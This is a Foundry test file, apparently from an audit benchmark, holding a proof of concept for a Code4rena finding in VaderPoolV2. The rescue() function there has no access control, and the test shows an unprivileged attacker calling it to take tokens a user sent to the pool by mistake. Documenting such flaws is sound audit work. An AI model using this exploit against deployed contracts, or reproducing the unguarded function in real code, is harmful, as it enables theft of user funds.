// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-11-vader__M21
// Bug: BasePoolV2.rescue(IERC20 foreignAsset) (inherited by VaderPoolV2) is external with no access control.
// Test shows: an unprivileged attacker can call rescue() to steal unaccounted foreignAsset tokens sent to the pool.

pragma solidity =0.8.9;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2021-11-vader/M21_VaderPoolV2/VaderPoolV2.sol";

contract PocERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        require(allowance[from][msg.sender] >= amount, "allow");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract VaderPoolV2_poc is Test {
    VaderPoolV2 pool;
    PocERC20 nativeAsset;
    PocERC20 foreignAsset;

    address user = address(0x1111);
    address attacker = address(0xBEEF);

    function setUp() public {
        nativeAsset = new PocERC20();
        foreignAsset = new PocERC20();
        pool = new VaderPoolV2(false, IERC20(address(nativeAsset)));
    }

    function test_rescue_siphonUnaccountedTokens() public {
        uint256 accidentalAmt = 250e18;
        foreignAsset.mint(user, accidentalAmt);

        // User accidentally transfers foreignAsset directly to the pool
        vm.prank(user);
        foreignAsset.transfer(address(pool), accidentalAmt);

        assertEq(foreignAsset.balanceOf(address(pool)), accidentalAmt);
        assertEq(foreignAsset.balanceOf(attacker), 0);

        // Any unauthorized attacker can call rescue() and steal the unaccounted tokens
        vm.prank(attacker);
        pool.rescue(IERC20(address(foreignAsset)));

        assertEq(foreignAsset.balanceOf(address(pool)), 0);
        assertEq(foreignAsset.balanceOf(attacker), accidentalAmt);
    }
}
